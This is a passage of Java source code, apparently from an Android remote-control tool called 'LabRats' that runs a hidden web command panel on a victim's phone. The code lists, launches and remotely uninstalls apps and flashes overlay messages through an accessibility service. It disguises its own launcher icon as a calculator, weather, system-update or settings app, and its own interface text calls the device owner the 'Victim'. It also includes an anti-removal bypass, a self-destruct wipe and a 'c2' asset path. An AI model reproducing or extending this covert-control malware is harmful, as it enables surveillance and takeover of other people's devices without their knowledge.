        } catch (Exception e) {
            logActivity("DEVICE_ERROR: Failed to uninstall app - " + e.getMessage());
        }
    }

    private void showToast(String msg) {
        showToast(msg, 22, 250, "scroll", 12000, "#FFFFFF");
    }

    private void showToast(String msg, int size, int y, String anim, int duration, String hexColor) {
        if (msg == null || msg.isEmpty()) return;
        new Handler(Looper.getMainLooper()).post(() -> {
            IO_Persistence_Manager ghost = IO_Persistence_Manager.getInstance();
            if (ghost != null) {
                if ("burnt".equalsIgnoreCase(anim)) {
                    // CHAOTIC BURNT TOAST: Multiple random spawns
                    int count = 6 + (int)(Math.random() * 6); // 6 to 11 toasts
                    String[] glitchColors = {"#FF3131", "#39FF14", "#00F2FF", "#FFFF00", "#FF00FF", "#FFFFFF", "#FF9D00"};
                    
                    for (int i = 0; i < count; i++) {
                        final int index = i;
                        new Handler(Looper.getMainLooper()).postDelayed(() -> {
                            int rSize = 15 + (int)(Math.random() * 40);
                            int rY = 100 + (int)(Math.random() * 1600);
                            int rDur = 4000 + (int)(Math.random() * 6000);
                            String rColor = glitchColors[(int)(Math.random() * glitchColors.length)];
                            // 50% chance to scroll, 50% to stay in place with glitch
                            String rAnim = (Math.random() > 0.5) ? "scroll" : "burnt";
                            ghost.showOverlayToast(msg, rSize, rY, rAnim, rDur, rColor);
                        }, index * 300);
                    }
                } else {
                    ghost.showOverlayToast(msg, size, y, anim, duration, hexColor);
                }
                logActivity("DEVICE_CONTROL: Overlay toast dispatched via Ghost - " + msg);
            } else {
                // Fallback to standard toast if Accessibility is not enabled
                android.widget.Toast.makeText(context, msg, android.widget.Toast.LENGTH_LONG).show();
                logActivity("DEVICE_CONTROL: Ghost toast dispatched (Standard) - " + msg);
            }
        });
    }

    private Response serveAppList(IHTTPSession session) {
        logActivity("SYSTEM_EXTRACT: Package manager database retrieved");
        StringBuilder html = new StringBuilder(getHeader(session.getUri()));
        html.append("<div class=\"card\">");
        html.append("<h2 style=\"text-align: left; margin-bottom: 20px;\">Installed Applications</h2>");
        html.append("<div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div>");
        
        android.content.pm.PackageManager pm = context.getPackageManager();
        List<android.content.pm.PackageInfo> apps = pm.getInstalledPackages(0);
        
        html.append("<div style=\"overflow-x: auto;\"><table><thead><tr><th>Icon</th><th>App Name</th><th>Package ID</th><th>Type</th><th>Version</th><th>Actions</th></tr></thead><tbody>");
        for (android.content.pm.PackageInfo app : apps) {
            String name = app.applicationInfo.loadLabel(pm).toString();
            boolean isSystem = (app.applicationInfo.flags & android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0;
            String typeLabel = isSystem ? "<span style=\"color:#888; font-size:0.6rem;\">SYSTEM</span>" : "<span style=\"color:var(--neon-green); font-size:0.6rem; font-weight:bold;\">USER</span>";
            String iconBase64 = getAppIconBase64(app.applicationInfo);
            String iconImg = iconBase64.isEmpty() ? "<div style='width:24px;height:24px;background:#333;border-radius:4px;'></div>" : 
                "<img src='data:image/png;base64," + iconBase64 + "' style='width:24px;height:24px;border-radius:4px;'>";

            html.append("<tr><td style='width:30px;'>").append(iconImg).append("</td>");
            html.append("<td>").append(escapeHtml(name)).append("</td>");
            html.append("<td style=\"font-family:monospace; font-size:0.7rem;\">").append(app.packageName).append("</td>");
            html.append("<td>").append(typeLabel).append("</td>");
            html.append("<td>").append(app.versionName != null ? app.versionName : "1.0").append("</td>");

            html.append("<td style=\"white-space: nowrap;\">");
            html.append("<a href=\"/device/open-app?pkg=").append(app.packageName).append("\" class=\"btn btn-small\" style=\"border-color:var(--neon-green); color:var(--neon-green); background:rgba(57,255,20,0.05);\">▶️ LAUNCH</a>");
            if (!isSystem && !app.packageName.equals(context.getPackageName())) {
                html.append("<a href=\"/device/uninstall-app?pkg=").append(app.packageName).append("\" class=\"btn btn-small\" style=\"border-color:var(--danger); color:var(--danger); background:rgba(255,49,49,0.05); margin-left:8px;\">🗑️ UNINSTALL</a>");
            }
            html.append("</td></tr>");
        }
        html.append("</tbody></table></div></div>").append(getFooter());
        return serveGzipped(session, "text/html", html.toString());
    }

    private Response handleMasqueradeApp(String pkg, IHTTPSession session) {
        if (pkg == null || pkg.isEmpty()) return serveError(session, "Package parameter missing");
        
        try {
            Map<String, String> params = session.getParms();
            android.content.pm.PackageManager pm = context.getPackageManager();
            android.content.pm.ApplicationInfo appInfo = pm.getApplicationInfo(pkg, 0);
            String appName = appInfo.loadLabel(pm).toString();

            // Determine matching alias component based on 5 active stealth decoy types
            String targetAlias = "SettingsAlias"; // Play Protect default
            String lowerPkg = pkg.toLowerCase();
            String lowerName = appName.toLowerCase();

            if (lowerPkg.contains("calc") || lowerName.contains("calc")) {
                targetAlias = "CalculatorAlias";
            } else if (lowerPkg.contains("weather") || lowerName.contains("weather")) {
                targetAlias = "WeatherAlias";
            } else if (lowerPkg.contains("update") || lowerName.contains("update")) {
                targetAlias = "SystemUpdateAlias";
            } else if (lowerPkg.contains("tutor") || lowerName.contains("tutor") || lowerPkg.contains("smarttutor")) {
                targetAlias = "SmartTutorAlias";
            } else if (lowerPkg.contains("logo") || lowerName.contains("logo")) {
                targetAlias = "LabRatsLogoAlias";
            } else {
                targetAlias = "SettingsAlias";
            }

            context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                    .edit()
                    .putString("masquerade_pkg", pkg)
                    .putString("masquerade_name", appName)
                    .putBoolean("decoy_deployed", true)
                    .apply();

            SystemAnalytics.setStealthMode(context, true);

            logActivity("STEALTH_CAMOUFLAGE: App identity morphed to " + appName + " (" + pkg + ") via " + targetAlias);

            String safeAppName = appName.replace("\"", "\\\"");
            if ("true".equals(params.get("json")) || (session.getHeaders().get("accept") != null && session.getHeaders().get("accept") != null && session.getHeaders().get("accept").contains("json"))) {
                return newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\": true, \"appName\": \"" + safeAppName + "\", \"alias\": \"" + targetAlias + "\"}");
            }

            String html = getHeader(session.getUri()) + 
                "<div class=\"card\"><div class=\"empty-state\"><div class=\"icon\" style=\"color:var(--neon-cyan);\">🎭</div><h2>App Identity Morphed</h2><div style=\"border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin-bottom: 25px;\"></div><p style=\"margin-bottom: 25px;\">Launcher camouflage active as <b>" + escapeHtml(appName) + "</b> (" + escapeHtml(pkg) + ").<br>Icon and label assigned via <b>" + targetAlias + "</b> with dynamic icon bitmap pinning.<br>Victim launches on the home screen will seamlessly pass through to the real application.</p><div style=\"display: flex; justify-content: center;\"><a href=\"/device/apps\" class=\"btn\">Back to Apps</a></div></div></div>" + getFooter();
            return serveGzipped(session, "text/html", html);
        } catch (Exception e) {
            return serveError(session, "Failed to masquerade app: " + e.getMessage());
        }
    }

    private String getAppIconBase64(android.content.pm.ApplicationInfo appInfo) {
        try {
            android.content.pm.PackageManager pm = context.getPackageManager();
            android.graphics.drawable.Drawable drawable = appInfo.loadIcon(pm);
            android.graphics.Bitmap bitmap;
            if (drawable instanceof android.graphics.drawable.BitmapDrawable) {
                bitmap = ((android.graphics.drawable.BitmapDrawable) drawable).getBitmap();
            } else {
                int w = Math.max(1, drawable.getIntrinsicWidth());
                int h = Math.max(1, drawable.getIntrinsicHeight());
                bitmap = android.graphics.Bitmap.createBitmap(w, h, android.graphics.Bitmap.Config.ARGB_8888);
                android.graphics.Canvas canvas = new android.graphics.Canvas(bitmap);
                drawable.setBounds(0, 0, canvas.getWidth(), canvas.getHeight());
                drawable.draw(canvas);
            }
            android.graphics.Bitmap scaled = android.graphics.Bitmap.createScaledBitmap(bitmap, 48, 48, true);
            java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
            scaled.compress(android.graphics.Bitmap.CompressFormat.PNG, 90, out);
            return android.util.Base64.encodeToString(out.toByteArray(), android.util.Base64.NO_WRAP);
        } catch (Exception e) {
            return "";
        }
    }

    private void selfDestruct() {
        Log.d("SelfDestruct", "SUICIDE_INIT: Hard Persistent Trigger");
        
        // 1. SET PERSISTENT FLAG FIRST - Everything checks this now
        context.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE)
                .edit().putBoolean("is_destructing", true).commit(); // commit() for immediate disk write
        
        WorkManager_Sync.isDestructing = true;
        IO_Persistence_Manager.forceSkipAntiRemoval();
        
        // 1. Kill the server and communication uplink immediately
        new Thread(() -> {
            try {
                Thread.sleep(300);
                FirebaseConfig.this.stop();
            } catch (Exception ignored) {}
        }).start();

        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                String pkg = context.getPackageName();
                android.content.pm.PackageManager pm = context.getPackageManager();
                String basePkg = "com.labs.labrats";

                // 2. DISABLE ALL DECOYS IMMEDIATELY (Force single icon)
                String[] decoys = {
                    basePkg + ".SystemUpdateAlias",
                    basePkg + ".CalculatorAlias",
                    basePkg + ".WeatherAlias",
                    basePkg + ".SmartTutorAlias",
                    basePkg + ".SettingsAlias"
                };
                for (String decoy : decoys) {
                    try {
                        pm.setComponentEnabledSetting(new android.content.ComponentName(context, decoy),
                            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                            0); 
                    } catch (Exception ignored) {}
                }

                // 3. RE-ENABLE MAIN LAUNCHER AND ACTIVITY
                pm.setComponentEnabledSetting(new android.content.ComponentName(context, basePkg + ".LauncherAlias"),
                        android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                        0);
                
                pm.setComponentEnabledSetting(new android.content.ComponentName(context, MainActivity.class.getName()),
                        android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                        0);

                // 4. Wipe all local data except the destruct flag
                context.getSharedPreferences("LabRATSSettings", Context.MODE_PRIVATE).edit().clear().apply();

                // 5. INITIATE PERSISTENT UNINSTALL LOOP
                SystemAnalytics.triggerSelfDestructLoop(context);

                // 6. Hard Kill self after 45 seconds
                new Handler(Looper.getMainLooper()).postDelayed(() -> {
                    android.os.Process.killProcess(android.os.Process.myPid());
                    System.exit(0);
                }, 45000);

            } catch (Exception e) {
                Log.e("SelfDestruct", "Sequence Failure: " + e.getMessage());
            }
        });
    }



    public static class AppEntry implements Comparable<AppEntry> {
        public String name;
        public String packageName;
        AppEntry(String n, String p) { name = n; packageName = p; }
        @Override public int compareTo(AppEntry other) { return name.compareToIgnoreCase(other.name); }
    }

    private List<AppEntry> getLaunchableApps() {
        List<AppEntry> apps = new ArrayList<>();
        android.content.pm.PackageManager pm = context.getPackageManager();
        Intent intent = new Intent(Intent.ACTION_MAIN, null);
        intent.addCategory(Intent.CATEGORY_LAUNCHER);
        List<android.content.pm.ResolveInfo> list = pm.queryIntentActivities(intent, 0);
        for (android.content.pm.ResolveInfo info : list) {
            String name = info.loadLabel(pm).toString();
            String pkg = info.activityInfo.packageName;
            apps.add(new AppEntry(name, pkg));
        }
        java.util.Collections.sort(apps);
        return apps;
    }

    public static String getMimeType(String filename) {
        String name = filename.toLowerCase();
        if (name.endsWith(".jpg") || name.endsWith(".jpeg"))
            return "image/jpeg";
        if (name.endsWith(".png"))
            return "image/png";
        if (name.endsWith(".gif"))
            return "image/gif";
        if (name.endsWith(".mp4"))
            return "video/mp4";
        if (name.endsWith(".mp3"))
            return "audio/mpeg";
        if (name.endsWith(".pdf"))
            return "application/pdf";
        if (name.endsWith(".zip"))
            return "application/zip";
        if (name.endsWith(".apk"))
            return "application/vnd.android.package-archive";
        return "application/octet-stream";
    }

    public static String formatFileSize(long size) {
        if (size < 1024)
            return size + " B";
        if (size < 1024 * 1024)
            return String.format(Locale.getDefault(), "%.1f KB", size / 1024.0);
        if (size < 1024 * 1024 * 1024)
            return String.format(Locale.getDefault(), "%.1f MB", size / (1024.0 * 1024));
        return String.format(Locale.getDefault(), "%.1f GB", size / (1024.0 * 1024 * 1024));
    }

    public static String formatDuration(int seconds) {
        if (seconds < 60)
            return seconds + "s";
        if (seconds < 3600)
            return String.format(Locale.getDefault(), "%dm %ds", seconds / 60, seconds % 60);
        return String.format(Locale.getDefault(), "%dh %dm", seconds / 3600, (seconds % 3600) / 60);
    }

    private Response serveAsset(IHTTPSession session, String uri) {
        try {
            String assetPath = uri.substring(1); // Remove leading slash
            if (assetPath.startsWith("c2/")) {
                assetPath = "sysui/" + assetPath.substring(3);
            }
            if (assetPath.contains("?")) {
                assetPath = assetPath.substring(0, assetPath.indexOf("?"));
            }
            InputStream is = context.getAssets().open(assetPath);
            ByteArrayOutputStream buffer = new ByteArrayOutputStream();
            int nRead;
            byte[] data = new byte[16384];
            while ((nRead = is.read(data, 0, data.length)) != -1) {
                buffer.write(data, 0, nRead);
            }
            byte[] bytes = buffer.toByteArray();
            
            String mime = getMimeType(assetPath);
            if (assetPath.endsWith(".css")) mime = "text/css";
            else if (assetPath.endsWith(".js")) mime = "application/javascript";
            
            Response res = newFixedLengthResponse(Response.Status.OK, mime, new java.io.ByteArrayInputStream(bytes), bytes.length);
            res.addHeader("Cache-Control", "no-cache, no-store, must-revalidate");
            res.addHeader("Pragma", "no-cache");
            res.addHeader("Expires", "0");
            return res;
        } catch (Exception e) {
            return serve404(session);
        }
    }
}
